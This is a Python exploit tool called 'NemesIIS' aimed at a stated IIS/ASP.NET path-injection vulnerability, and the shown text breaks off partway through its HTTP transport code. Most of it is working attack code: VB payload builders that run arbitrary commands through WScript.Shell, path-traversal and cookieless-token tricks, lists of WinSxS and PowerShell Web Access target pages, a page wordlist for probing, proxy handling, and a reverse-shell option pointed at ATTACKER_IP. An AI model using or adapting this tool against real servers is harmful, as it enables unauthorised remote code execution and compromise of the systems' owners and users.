#!/usr/bin/env python3
"""NemesIIS — CVE-2026-142748 exploit.

Usage:
  python3 nemesiis.py -t TARGET -c whoami
  python3 nemesiis.py -t TARGET -p page.aspx -c "dir C:\\"
  python3 nemesiis.py -t TARGET --revshell --lhost ATTACKER_IP
  python3 nemesiis.py -t TARGET --probe

Exit codes:
  0  command output returned
  1  no exploitable page found
  2  invalid arguments
  3  payload executed, output discarded (re-run with --flush)
"""
from __future__ import annotations

import argparse
import dataclasses
import enum
import html
import io
import json
import logging
import random
import re
import socket
import http.server
import os
import select
import socketserver
import ssl
import string
import struct
import sys
import threading
import urllib.parse
from typing import Dict, List, Optional, Sequence, Tuple

LOG = logging.getLogger("nemesiis")


# --------------------------------------------------------------------------- #
# Constants
# --------------------------------------------------------------------------- #

# Characters that are legal in an NTFS file name but still meaningful to the
# VB/C# lexer.  They let us write source code from inside a string literal.
LINE_SEPARATOR = "\u2028"   # U+2028: a real newline for the compiler
OPEN_QUOTE = "\u201c"       # U+201C: opens a VB string literal
CLOSE_QUOTE = "\u201d"      # U+201D: closes the #ExternalSource path string


# Measured padding window for the injected path segment.  The lower bound is
# enforced by IsSuspiciousPhysicalPath, the upper bound by the 248-character
# per-component limit of the Win32 path APIs.
MIN_PADDING = 237
MAX_PADDING = 254

# ASP.NET default for <httpRuntime maxUrlLength="260">.  The decoded request
# path, including the leading '/', must stay within this limit.
DEFAULT_MAX_URL_LENGTH = 260

# '...' is preserved by IIS but folded to '..' by Windows canonicalisation.
TRAVERSAL_MARKER = "..."

# Name of the query parameter / request header used to carry the command.
QUERY_PARAMETER = "X"
HEADER_NAME = "X-Cmd"

# ASP.NET default for <httpRuntime maxQueryString="2048">.  Longer query
# strings are rejected by IIS before the page is ever compiled, which looks
# like a 404 and is easy to misdiagnose.
DEFAULT_MAX_QUERY_LENGTH = 2048

# Pages probed when --page is omitted.  Sorted by likelihood; every entry is
# short enough to fit the '/.../<page>' tail within the URL budget.
DEFAULT_PAGE_CANDIDATES: Tuple[str, ...] = (
    "v.aspx",
    "x.aspx",
    "p.aspx",
    "p2.aspx",
    "test.aspx",
    "Default.aspx",
    "default.aspx",
    "Index.aspx",
    "index.aspx",
    "Home.aspx",
    "WebForm1.aspx",
)

# Extended page list for --wordlist built-in.  Covers common ASP.NET
# scaffolding, admin, authentication and error pages across frameworks.
EXTENDED_PAGE_CANDIDATES: Tuple[str, ...] = DEFAULT_PAGE_CANDIDATES + (
    "Login.aspx",
    "login.aspx",
    "Error.aspx",
    "Admin.aspx",
    "admin.aspx",
    "Web.aspx",
    "Contact.aspx",
    "About.aspx",
    "Search.aspx",
    "Site.master",
    "Main.master",
    "Register.aspx",
    "Logout.aspx",
    "Account.aspx",
    "Profile.aspx",
    "Settings.aspx",
    "Upload.aspx",
    "Report.aspx",
    "Dashboard.aspx",
    "Status.aspx",
    "Health.aspx",
    "Api.aspx",
    "Service.aspx",
    "Handler.ashx",
    "h.ashx",
    "s.asmx",
    "Service.asmx",
    "WebService.asmx",
    "Api.asmx",
    "Data.ashx",
    "Export.ashx",
    "Import.ashx",
    "File.ashx",
    "Image.ashx",
    "Download.ashx",
    "Upload.ashx",
)

# File extensions that ASP.NET compiles at runtime with #ExternalSource.
# Characters that cannot appear literally in a URL path segment because they
# are invalid in file names (File.Exists would fail -> 404), are rejected by
# ASP.NET path validation (-> 400) or would terminate the segment.
INLINE_FORBIDDEN_CHARS = frozenset('<>:"/\\|?*')

# Compiler diagnostics we know how to explain.
COMPILER_HINTS = {
    "BC30217": 'page sets Debug="true" -- NOT exploitable '
               '(ExternalChecksum needs 3 strings, ExternalSource needs '
               'string+int; no single closing satisfies both)',
    "BC30627": 'page sets Debug="true" -- NOT exploitable '
               '(same incompatible-directive limitation as BC30217)',
    "BC30429": "End Sub without a matching Sub (injection point is not a method body)",
    "BC30289": "Shared Sub New cannot appear inside a method body; "
               "retrying with method-body payload (page has no <script runat=server> block)",
    "BC30269": "duplicate Sub New signature",
    "BC30516": "duplicate definition of the injected type",
    "BC42035": "invalid GUID in #ExternalChecksum (debug page side effect)",
    "BC30012": '#If without matching #End If (balanced nesting required)',
    "BC30001": '.ashx/.asmx handler -- NOT exploitable '
               '(injection lands at compilation-unit scope where only '
               'declarations are valid; Shared Sub New needs a class body)',
}


# ASP.NET cookieless session token.  aspnet_filter.dll strips it from the URL
# before the managed pipeline sees it, but IIS has already computed the
# physical path using the full URL.  Used in WinSxS mode to extend the URL
# past what maxUrlLength would normally allow.
COOKIELESS_TOKEN = "(X(A))"

# Known WinSxS directories containing aspnet_webadmin/default.aspx.
# A VB WebForms page shipped with every Windows that has .NET Framework 4.x.
#
# Format: {arch}_netfx4-aspnet_webadmin_{pubkey}_{version}_none_{hash}
# Public-key token b03f5f7f11d50a3a is Microsoft's standard .NET key.
# The hash is an SxS identity hash that varies with arch and version.
#
# x86 entries cover both 32-bit and 64-bit Windows (the x86 WinSxS component
# exists on 64-bit Windows for WoW64, and ASP.NET compiles any .aspx it can
# reach regardless of the directory's architecture tag).
KNOWN_WINSXS_DIRS: Tuple[str, ...] = (
    # x86: Win 10 / 11 / Server 2016+ in-box and offline installers
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",  # 4.8.1 Win 11
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3",    # 4.8.1 Server 2025
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",    # 4.8.1 offline
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",    # 4.8 Server 2022
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15805.0_none_ef6dd2b1186a2bbe",    # 4.8 Win 10 (lab)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",  # 4.8 offline v1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.551_none_e43af837be6f8353",  # 4.8 offline v2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",    # 4.7.2 Server 2019
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb", # 4.7.2 offline
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90", # 4.7.1 offline
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f", # 4.7 offline
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22",    # 4.6.2 Server 2016
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6", # 4.6.2 offline
    # x86: Win 8.1 / Server 2012 R2 offline installers
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",  # 4.8
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",  # 4.7.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",  # 4.7.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",  # 4.7
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3",  # 4.6.2
    # x86: Win 8 / Server 2012 offline installers
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc",  # 4.8
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819",  # 4.7.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb",  # 4.7.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee",  # 4.7
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f",  # 4.6.2
    # amd64: lab-verified entries
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",  # 4.8.1 (lab)
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15805.0_none_a7c09bda03ee02b8",  # 4.8 (lab)
)

# PowerShell Web Access logon.aspx - available on Server editions with the
# PSWA role enabled (Server 2012+).  These are WinSxS resource directories
# containing en-US localised web pages.  Each entry is (dir, page).
KNOWN_PSWA_DIRS: Tuple[Tuple[str, str], ...] = (
    ("msil_microsoft-windows-p..ccess-web.resources_31bf3856ad364e35_10.0.17763.1_en-us_2af6e2a5d0b64d6c",
     "logon.aspx"),  # Server 2019
    ("msil_microsoft-windows-p..ccess-web.resources_31bf3856ad364e35_10.0.20348.1_en-us_c39ff644419377e9",
     "logon.aspx"),  # Server 2022
    ("msil_microsoft-windows-p..ccess-web.resources_31bf3856ad364e35_10.0.14393.0_en-us_67a5643b8f3f85d7",
     "logon.aspx"),  # Server 2016
)

# WinSxS page name inside each directory.
WINSXS_PAGE = "default.aspx"

# Default depth of the site root below the drive letter.
# C:\inetpub\wwwroot = 3 path components.  Each "..." traversal goes up one.
# A margin of extra traversals is harmless: Windows ignores ".." above the
# drive root.
DEFAULT_WEBROOT_DEPTH = 3
WINSXS_TRAVERSAL_MARGIN = 5  # extra "..." segments as safety margin


# --------------------------------------------------------------------------- #
# Errors
# --------------------------------------------------------------------------- #

class NemesiisError(Exception):
    """Base class for all errors raised by this tool."""


class TargetError(NemesiisError):
    """The --target value cannot be parsed."""


class PageTooLongError(NemesiisError):
    """The '/.../<page>' tail does not fit into the URL budget."""


class PayloadTooLargeError(NemesiisError):
    """The encoded payload does not fit into the padding window."""


class ChannelError(NemesiisError):
    """The chosen command channel cannot carry this command."""


class TransportError(NemesiisError):
    """The HTTP exchange failed or the response could not be parsed."""


# --------------------------------------------------------------------------- #
# URL encoding
# --------------------------------------------------------------------------- #

def encode_path_segment(text: str) -> str:
    """Percent-encode *text* so it is safe to use as a single path segment.

    Printable ASCII characters that are legal inside a path segment are kept,
    everything else (reserved delimiters, non-ASCII code points such as the
    quotation marks and the line separator) is UTF-8 percent-encoded.
    """
    encoded: List[str] = []
    for character in text:
        codepoint = ord(character)
        if character == "#":
            encoded.append("%23")          # fragment delimiter
        elif character == "?":
            encoded.append("%3F")          # query delimiter
        elif character == "%":
            encoded.append("%25")          # escape character itself
        elif character == "+":
            encoded.append("%2B")          # must not become a space
        elif character == " ":
            encoded.append("%20")
        elif character == '"':
            encoded.append("%22")
        elif character == "'":
            encoded.append("%27")
        elif character == "&":
            encoded.append("%26")
        elif character == "<":
            encoded.append("%3C")
        elif character == ">":
            encoded.append("%3E")
        elif character == ":":
            encoded.append("%3A")          # NTFS alternate data stream
        elif character == "|":
            encoded.append("%7C")          # NTFS forbidden
        elif 0x20 < codepoint < 0x7F:
            encoded.append(character)
        else:
            encoded.append("".join("%%%02X" % byte
                                   for byte in character.encode("utf-8")))
    return "".join(encoded)


def can_use_inline(command: str) -> bool:
    """Return True when *command* can be embedded directly in a path segment.

    Path separators would split the segment, characters that are invalid in
    Windows file names make File.Exists fail (404), and control characters
    are rejected by ASP.NET path validation.
    """
    return not any(
        character in INLINE_FORBIDDEN_CHARS or ord(character) < 0x20
        for character in command
    )


# --------------------------------------------------------------------------- #
# Payload construction
# --------------------------------------------------------------------------- #

class TraversalGadget(enum.Enum):
    """How the injected path segment traverses back to the target page."""

    TRIPLE_DOT = "triple-dot"
    DOT_DOT_SPACE = "dot-dot-space"


class ExploitMode(enum.Enum):
    """Which targeting strategy to use."""

    VBPAGE = "vbpage"
    WINSXS = "winsxs"
    AUTO = "auto"


class CommandChannel(enum.Enum):
    """How the command is delivered to the injected VB code."""

    INLINE = "inline"
    QUERY = "query"
    HEADER = "header"


def build_vb_payload(exec_expression: str) -> str:
    """Build the VB source fragment that is smuggled through the path.

    The fragment closes the directive's string literal and its argument list,
    then defines a type initialiser that runs while the page is compiled.  The
    preprocessor guard keeps only the first of the several injection points
    active, which is what makes the injected members legal.
    """
    statement = (
        "c.Response.Write(CreateObject("
        + OPEN_QUOTE + "WScript.Shell" + CLOSE_QUOTE
        + ").Exec(" + exec_expression + ").StdOut.ReadAll())"
    )
    source_lines = [
        CLOSE_QUOTE + ",1)",
        "#If P=0",
        "Shared Sub New",
        "Dim c=HttpContext.Current",
        statement,
        "End Sub",
        "#Const P=1",
        "#End If",
        "'",
    ]
    return LINE_SEPARATOR.join(source_lines)


def build_vb_method_payload(exec_expression: str) -> str:
    """Build a VB payload that works inside a method body.

    For pages without a <script runat="server"> block, the #ExternalSource
    directive appears only inside __BuildControlTree().  Shared Sub New is
    illegal there (BC30289), so this variant injects executable statements
    directly.  The preprocessor guard still prevents duplicate execution.
    """
    statement = (
        "c.Response.Write(CreateObject("
        + OPEN_QUOTE + "WScript.Shell" + CLOSE_QUOTE
        + ").Exec(" + exec_expression + ").StdOut.ReadAll())"
    )
    source_lines = [
        CLOSE_QUOTE + ",1)",
        "#If P=0",
        "Dim c=HttpContext.Current",
        statement,
        "#Const P=1",
        "#End If",
        "'",
    ]
    return LINE_SEPARATOR.join(source_lines)


def build_vb_method_flush_payload(exec_expression: str) -> str:
    """Method-body flush variant: statements only, no Sub New wrapper."""
    exec_write = (
        "r.Write(CreateObject("
        + OPEN_QUOTE + "WScript.Shell" + CLOSE_QUOTE
        + ").Exec(" + exec_expression + ").StdOut.ReadAll())"
    )
    marker_write = (
        "r.Write(" + OPEN_QUOTE + FLUSH_MARKER + CLOSE_QUOTE + ")"
    )
    source_lines = [
        CLOSE_QUOTE + ",1)",
        "#If P=0",
        "Dim c=HttpContext.Current",
        "Dim r=c.Response",
        "r.BufferOutput=False",
        marker_write,
        exec_write,
        marker_write,
        "r.Flush()",
        "#Const P=1",
        "#End If",
        "'",
    ]
    return LINE_SEPARATOR.join(source_lines)


def build_vb_custom_method_payload(vb_body: str) -> str:
    """Method-body variant for custom VB code."""
    adapted = vb_body.replace('"', OPEN_QUOTE)
    adapted = adapted.replace("\r\n", LINE_SEPARATOR)
    adapted = adapted.replace("\n", LINE_SEPARATOR)
    adapted = adapted.replace("\r", LINE_SEPARATOR)
    adapted = adapted.strip(LINE_SEPARATOR)
    source_lines = [
        CLOSE_QUOTE + ",1)",
        "#If P=0",
        "Dim c=HttpContext.Current",
        adapted,
        "#Const P=1",
        "#End If",
        "'",
    ]
    return LINE_SEPARATOR.join(source_lines)


def build_vb_custom_method_flush_payload(vb_body: str) -> str:
    """Method-body flush variant for custom VB code."""
    adapted = vb_body.replace('"', OPEN_QUOTE)
    adapted = adapted.replace("\r\n", LINE_SEPARATOR)
    adapted = adapted.replace("\n", LINE_SEPARATOR)
    adapted = adapted.replace("\r", LINE_SEPARATOR)
    adapted = adapted.strip(LINE_SEPARATOR)
    marker_write = (
        "r.Write(" + OPEN_QUOTE + FLUSH_MARKER + CLOSE_QUOTE + ")"
    )
    source_lines = [
        CLOSE_QUOTE + ",1)",
        "#If P=0",
        "Dim c=HttpContext.Current",
        "Dim r=c.Response",
        "r.BufferOutput=False",
        marker_write,
        adapted,
        marker_write,
        "r.Flush()",
        "#Const P=1",
        "#End If",
        "'",
    ]
    return LINE_SEPARATOR.join(source_lines)


def _exec_expression(command: str, channel: CommandChannel) -> str:
    """Return the VB expression that evaluates to the command string."""
    if channel is CommandChannel.INLINE:
        return OPEN_QUOTE + command + CLOSE_QUOTE
    if channel is CommandChannel.QUERY:
        return "c.Request(" + OPEN_QUOTE + QUERY_PARAMETER + CLOSE_QUOTE + ")"
    if channel is CommandChannel.HEADER:
        return ("c.Request.Headers(" + OPEN_QUOTE + HEADER_NAME
                + CLOSE_QUOTE + ")")
    raise ValueError("unsupported channel: %r" % (channel,))


# Debug="true" pages are NOT exploitable.  Empirical proof:
#
#   ExternalChecksum expects: ("path", "guid_string", "hash_string")
#   ExternalSource expects:   ("path", line_integer)
#
# The same path text appears in both directives.  Any closing that satisfies
# ExternalChecksum's 3-string signature (e.g. curly-quote ,"","") ) produces
# BC30204 on ExternalSource (integer expected).  Any closing that satisfies
# ExternalSource's string+int signature (e.g. ,1) ) produces BC30217 on
# ExternalChecksum (string expected).
#
# Absorbing the second directive with #If False Then fails because the VB
# preprocessor requires balanced #If/#End If nesting.  The payload appears
# twice in the generated source (once per directive), so each occurrence
# contributes the same nesting imbalance.  Two identical imbalances sum to
# zero only when each is zero -- meaning every #If has a matching #End If,
# which makes the #If False block empty and therefore useless for absorption.
#
# BC30012 ("Block '#If' must end with matching '#End If'") confirmed on
# IIS 10 / .NET FW 4.8.1 when attempting unterminated #If False Then.


def build_vb_flush_payload(exec_expression: str) -> str:
    """Build a payload that flushes output before the page can discard it.

    Pages that throw during their lifecycle (exit code 3) run the type
    initialiser successfully but ASP.NET replaces the buffered output with
    an error page.  This variant disables response buffering and writes the
    command output between ``_NMS_`` markers, then flushes to commit data to
    the wire.  The markers let the client extract output from the mixed
    response.

    Three separate Write calls avoid VB ``&``/``+`` operators in the path
    (ASP.NET rejects ``&`` via request validation; ``+`` can interact with
    Windows short-filename resolution).  The ``r`` alias for
    ``c.Response`` keeps total length within the 237..254-char window.
    """
    exec_write = (
        "r.Write(CreateObject("
        + OPEN_QUOTE + "WScript.Shell" + CLOSE_QUOTE
        + ").Exec(" + exec_expression + ").StdOut.ReadAll())"
    )
    marker_write = (
        "r.Write(" + OPEN_QUOTE + FLUSH_MARKER + CLOSE_QUOTE + ")"
    )
    source_lines = [
        CLOSE_QUOTE + ",1)",
        "#If P=0",
        "Shared Sub New",
        "Dim c=HttpContext.Current",
        "Dim r=c.Response",
        "r.BufferOutput=False",
        marker_write,
        exec_write,
        marker_write,
        "r.Flush()",
        "End Sub",
        "#Const P=1",
        "#End If",
        "'",
    ]
    return LINE_SEPARATOR.join(source_lines)


FLUSH_MARKER = "_NMS_"


def build_vb_custom_flush_payload(vb_body: str) -> str:
    """Wrap user VB code with flush mechanics for exit-code-3 pages.

    Like ``build_vb_custom_payload`` but adds ``BufferOutput=False``,
    ``_NMS_`` markers around the user code, and ``Flush()``.  The user's
    code should use ``r`` (alias for ``c.Response``) for output.

    The overhead is ~170 chars, leaving ~84 chars for user code within the
    254-char padding window.
    """
    adapted = vb_body.replace('"', OPEN_QUOTE)
    adapted = adapted.replace("\r\n", LINE_SEPARATOR)
    adapted = adapted.replace("\n", LINE_SEPARATOR)
    adapted = adapted.replace("\r", LINE_SEPARATOR)
    adapted = adapted.strip(LINE_SEPARATOR)
    marker_write = (
        "r.Write(" + OPEN_QUOTE + FLUSH_MARKER + CLOSE_QUOTE + ")"
    )
    source_lines = [
        CLOSE_QUOTE + ",1)",
        "#If P=0",
        "Shared Sub New",
        "Dim c=HttpContext.Current",
        "Dim r=c.Response",
        "r.BufferOutput=False",
        marker_write,
        adapted,
        marker_write,
        "r.Flush()",
        "End Sub",
        "#Const P=1",
        "#End If",
        "'",
    ]
    return LINE_SEPARATOR.join(source_lines)


def extract_flushed_output(body: bytes, encoding: str = "auto") -> Optional[str]:
    """Extract command output from a flush-payload response body.

    Returns the text between the ``_NMS_`` markers, or None if the
    markers are not present (payload did not execute or output was not flushed).
    """
    text = decode_body(body, encoding)
    start = text.find(FLUSH_MARKER)
    if start < 0:
        return None
    start += len(FLUSH_MARKER)
    end = text.find(FLUSH_MARKER, start)
    if end < 0:
        return text[start:]
    return text[start:end]


CUSTOM_VB_FORBIDDEN = frozenset("\\/:*?|")
CUSTOM_VB_FORBIDDEN_URL = frozenset("&+")


def validate_custom_vb(vb_body: str) -> Optional[str]:
    """Check *vb_body* for characters that cannot survive in the URL path.

    Returns None if the code is safe, or a human-readable error message
    describing the offending characters and their workarounds.
    """
    found_path: List[str] = []
    found_url: List[str] = []
    for ch in CUSTOM_VB_FORBIDDEN:
        if ch in vb_body:
            found_path.append(repr(ch))
    for ch in CUSTOM_VB_FORBIDDEN_URL:
        if ch in vb_body:
            found_url.append(repr(ch))
    if not found_path and not found_url:
        return None
    parts: List[str] = []
    if found_path:
        parts.append(
            "NTFS-forbidden characters " + ", ".join(found_path)
            + " cannot appear in the URL path; "
            "use Chr(N) + String.Concat() instead "
            "(e.g. Chr(92) for '\\', Chr(58) for ':', Chr(47) for '/')"
        )
    if found_url:
        parts.append(
            "URL-unsafe characters " + ", ".join(found_url)
            + " cause ASP.NET request validation or path resolution errors; "
            "use Chr(N) + String.Concat() instead "
            "(e.g. Chr(38) for '&', Chr(43) for '+')"
        )
    return "; ".join(parts)


def build_vb_custom_payload(vb_body: str, compact: bool = False) -> str:
    """Build a payload using user-supplied VB code as the Sub New body.

    The *vb_body* text is placed inside the ``Shared Sub New`` member with
    ``Dim c=HttpContext.Current`` already defined.  Standard newlines in
    *vb_body* are replaced with LINE_SEPARATOR so they survive in the URL
    path segment.  The variable ``c`` (HttpContext.Current) is available.

    When *compact* is True, the ``Dim c`` line is omitted to save 25
    characters.  Use this only when the VB code does not reference ``c``.

    ASCII ``"`` is automatically converted to the Unicode curly quote
    OPEN_QUOTE (U+201C) which the VB compiler normalises back to ``"``
    during lexing.  This is necessary because ``"`` is forbidden in NTFS
    file names and would cause a 404.

    Characters ``\\ / : * ? | & +`` cannot be automatically converted and
    must be avoided in the VB source; call ``validate_custom_vb`` first.
    """
    adapted = vb_body.replace('"', OPEN_QUOTE)
    adapted = adapted.replace("\r\n", LINE_SEPARATOR)
    adapted = adapted.replace("\n", LINE_SEPARATOR)
    adapted = adapted.replace("\r", LINE_SEPARATOR)
    adapted = adapted.strip(LINE_SEPARATOR)
    source_lines = [
        CLOSE_QUOTE + ",1)",
        "#If P=0",
        "Shared Sub New",
    ]
    if not compact:
        source_lines.append("Dim c=HttpContext.Current")
    source_lines += [
        adapted,
        "End Sub",
        "#Const P=1",
        "#End If",
        "'",
    ]
    return LINE_SEPARATOR.join(source_lines)


def build_payload(command: str, channel: CommandChannel,
                  flush: bool = False,
                  custom_vb: Optional[str] = None,
                  method_body: bool = False,
                  compact: bool = False) -> str:
    """Return the VB payload for *command* delivered over *channel*.

    When *custom_vb* is set, it replaces the default command-execution body.
    When *flush* is True, uses the flush variant that commits output to the
    wire before page code can discard it (for exit-code-3 pages).
    When *method_body* is True, uses statement-only payloads (no Shared Sub
    New) for pages without <script runat="server"> blocks where the injection
    lands inside __BuildControlTree.
    When *compact* is True, skips ``Dim c=HttpContext.Current`` to save space.
    """
    if custom_vb is not None:
        if method_body:
            if flush:
                return build_vb_custom_method_flush_payload(custom_vb)
            return build_vb_custom_method_payload(custom_vb)
        if flush:
            return build_vb_custom_flush_payload(custom_vb)
        return build_vb_custom_payload(custom_vb, compact=compact)
    expression = _exec_expression(command, channel)
    if method_body:
        if flush:
            return build_vb_method_flush_payload(expression)
        return build_vb_method_payload(expression)
    if flush:
        return build_vb_flush_payload(expression)
    return build_vb_payload(expression)


def build_query(command: str,
                max_query_length: int = DEFAULT_MAX_QUERY_LENGTH) -> str:
    """Percent-encode *command* for the query-string channel.

    IIS rejects query strings longer than ``maxQueryString`` before the page
    is compiled, so the length is checked locally to produce a clear error
    instead of a misleading 404.
    """
    query = "?" + QUERY_PARAMETER + "=" + urllib.parse.quote(command, safe="")
    if len(query) > max_query_length:
        raise ChannelError(
            "encoded query of %d characters exceeds maxQueryString=%d; "
            "shorten the command or raise <httpRuntime maxQueryString> "
            "on the target" % (len(query), max_query_length)
        )
    return query


def select_channels(command: str,
                    requested: Optional[CommandChannel]) -> List[CommandChannel]:
    """Return the channels to try, in order of preference.

    An explicit request wins.  Otherwise the command is embedded inline when
    that is possible, falling back to the query string (which is not counted
    against maxUrlLength).  The header channel is only used on request because
    header values are restricted to latin-1.
    """
    if requested is not None:
        return [requested]
    if can_use_inline(command):
        return [CommandChannel.INLINE, CommandChannel.QUERY]
    return [CommandChannel.QUERY]


def with_shell(command: str, use_shell: bool = True) -> str:
    """Wrap *command* in ``cmd /c`` so shell built-ins can be executed.

    WScript.Shell.Exec creates a process directly and cannot run built-ins
    such as ``dir`` or ``echo``; without the prefix they raise
    IO.FileNotFoundException.
    """
    if not use_shell:
        return command
    if re.match(r"(?i)^cmd(?:\.exe)?\s", command.strip()):
        return command
    return "cmd /c " + command


# --------------------------------------------------------------------------- #
# Injection path construction
# --------------------------------------------------------------------------- #

@dataclasses.dataclass(frozen=True)
class InjectionPath:
    """A ready-to-send request target plus the padding length that was used."""

    request_target: str
    padding_length: int


def _encode_traversal(gadget: TraversalGadget) -> str:
    """Return the percent-encoded traversal segment for use in a URL."""
    if gadget is TraversalGadget.TRIPLE_DOT:
        return TRAVERSAL_MARKER
    return "..%20"


def build_injection_path(payload: str,
                         page: str,
                         max_url_length: int = DEFAULT_MAX_URL_LENGTH,
                         rng: Optional[random.Random] = None,
                         gadget: TraversalGadget = TraversalGadget.TRIPLE_DOT,
                         ) -> InjectionPath:
    """Turn *payload* into a request path that resolves to *page*.

    The payload becomes the first path segment, padded to a random length
    inside the accepted window.  Randomising the padding gives every request a
    distinct virtual path, which forces ASP.NET to recompile the page and
    therefore re-run the type initialiser.
    """
    rng = rng or random.Random()
    page = page.strip().lstrip("/")
    if not page:
        raise PageTooLongError("the target page must not be empty")

    trav = _encode_traversal(gadget)
    tail = "/" + trav + "/" + page
    max_tail = max_url_length - 1 - MIN_PADDING
    if len(tail) > max_tail:
        raise PageTooLongError(
            "'%s' does not fit: the '%s' tail is %d characters, the budget "
            "allows %d (maxUrlLength=%d)"
            % (page, tail, len(tail), max_tail, max_url_length)
        )

    high = min(MAX_PADDING, max_url_length - 1 - len(tail))
    if len(payload) > high:
        raise PayloadTooLargeError(
            "payload of %d characters exceeds the %d-character padding window"
            % (len(payload), high)
        )

    padding_length = rng.randint(max(MIN_PADDING, len(payload)), high)
    filler = payload + "".join(
        rng.choices(string.ascii_lowercase, k=padding_length - len(payload))
    )
    return InjectionPath("/" + encode_path_segment(filler) + tail, padding_length)


def build_winsxs_path(payload: str,
                      winsxs_dir: str,
                      depth: int = DEFAULT_WEBROOT_DEPTH,
                      rng: Optional[random.Random] = None,
                      gadget: TraversalGadget = TraversalGadget.TRIPLE_DOT,
                      page: str = WINSXS_PAGE,
                      ) -> InjectionPath:
    """Build an injection path targeting a WinSxS aspnet_webadmin page.

    The path traverses up from the site root to the drive root, then down
    into ``C:\\Windows\\WinSxS\\<dir>\\default.aspx``.  The cookieless
    session token ``/(X(A))/`` is prepended so aspnet_filter strips it,
    keeping the apparent URL shorter for maxUrlLength enforcement.

    The number of traversal segments is *depth* plus a margin; extra ".."
    above the drive root are harmless (Windows ignores them).
    """
    rng = rng or random.Random()
    trav = _encode_traversal(gadget)
    n_trav = depth + WINSXS_TRAVERSAL_MARGIN
    traversals = ("/" + trav) * n_trav
    forward = "/Windows/WinSxS/" + winsxs_dir + "/" + page

    padding_length = rng.randint(MIN_PADDING, MAX_PADDING)
    if len(payload) > padding_length:
        padding_length = min(len(payload), MAX_PADDING)
        if len(payload) > MAX_PADDING:
            raise PayloadTooLargeError(
                "payload of %d characters exceeds the %d-character padding "
                "window" % (len(payload), MAX_PADDING)
            )
    filler = payload + "".join(
        rng.choices(string.ascii_lowercase, k=padding_length - len(payload))
    )
    path = ("/(" + COOKIELESS_TOKEN + ")/"
            + encode_path_segment(filler)
            + traversals + forward)
    return InjectionPath(path, padding_length)


# --------------------------------------------------------------------------- #
# HTTP transport
# --------------------------------------------------------------------------- #

@dataclasses.dataclass(frozen=True)
class Target:
    """A parsed --target value."""

    scheme: str
    host: str
    port: int


def _default_port(scheme: str) -> int:
    return 443 if scheme == "https" else 80


def parse_target(value: str) -> Target:
    """Parse ``host``, ``host:port``, ``http://host`` or ``https://host:port``."""
    value = value.strip()
    scheme, separator, remainder = value.partition("://")
    if not separator:
        scheme, remainder = "http", value
    scheme = scheme.lower()
    if scheme not in ("http", "https"):
        raise TargetError("unsupported scheme '%s' (expected http or https)" % scheme)

    remainder = remainder.split("/", 1)[0]
    if remainder.startswith("["):                     # IPv6 literal
        host, _, closing = remainder[1:].partition("]")
        port = int(closing[1:]) if closing.startswith(":") else None
    elif ":" in remainder:
        host, _, raw_port = remainder.rpartition(":")
        try:
            port = int(raw_port) if raw_port else None
        except ValueError as exc:
            raise TargetError("invalid port in '%s'" % value) from exc
    else:
        host, port = remainder, None

    if not host:
        raise TargetError("missing host in '%s'" % value)
    return Target(scheme, host, _default_port(scheme) if port is None else port)


@dataclasses.dataclass(frozen=True)
class HttpResponse:
    """A parsed HTTP response."""

    status_code: int
    reason: str
    headers: dict
    body: bytes

    @property
    def succeeded(self) -> bool:
        return 200 <= self.status_code < 300


@dataclasses.dataclass(frozen=True)
class ProxyConfig:
    """A parsed --proxy value."""

    scheme: str
    host: str
    port: int


def parse_proxy(value: str) -> ProxyConfig:
    """Parse ``socks5://host:port`` or ``http://host:port``."""
    value = value.strip()
    scheme, sep, rest = value.partition("://")
    if not sep:
        scheme, rest = "socks5", value
    scheme = scheme.lower()
    if scheme not in ("socks5", "socks4", "http"):
        raise TargetError("unsupported proxy scheme '%s'" % scheme)
    if ":" in rest:
        host, _, raw_port = rest.rpartition(":")
        try:
            port = int(raw_port)
        except ValueError as exc:
            raise TargetError("invalid proxy port in '%s'" % value) from exc
    else:
        host = rest
        port = 1080
    return ProxyConfig(scheme, host, port)


